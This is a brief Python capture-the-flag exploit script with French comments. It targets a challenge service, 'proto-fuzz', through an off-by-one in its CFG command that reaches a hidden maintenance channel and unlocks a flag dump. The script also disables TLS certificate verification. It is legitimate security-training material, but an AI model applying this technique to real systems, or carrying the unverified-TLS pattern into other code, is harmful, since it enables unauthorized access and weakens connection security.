#!/usr/bin/env python3
"""proto-fuzz (FZLP/1) exploit: off-by-one dans la boucle d'entrées de CFG.
CFG n lit n+1 entrées (boucle k<=n). CFG 3 écrit l'entrée 3 vers le canal de
maintenance caché (canal 3), ce qui déverrouille DUMP -> flag.
"""
import socket, ssl, sys, time

HOST = sys.argv[1] if len(sys.argv) > 1 else "rcguq2c3v2wkz7vm.t.ctf.tg"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
raw = socket.create_connection((HOST, PORT), timeout=10)
s = ctx.wrap_socket(raw, server_hostname=HOST)

def recv_all(sock, t=1.5):
    sock.settimeout(t); data = b""
    try:
        while True:
            c = sock.recv(4096)
            if not c: break
            data += c
    except socket.timeout:
        pass
    return data

def send(line): s.sendall(line.encode() + b"\n")

print("<<", recv_all(s).decode(errors="replace"))
for cmd in ["CFG 3", "00", "00", "00", "07"]:
    send(cmd); time.sleep(0.1)
print("<< (apres CFG)", recv_all(s).decode(errors="replace"))
send("STAT"); print("<< STAT", recv_all(s).decode(errors="replace"))
send("DUMP"); print("<< DUMP", recv_all(s).decode(errors="replace"))
s.close()
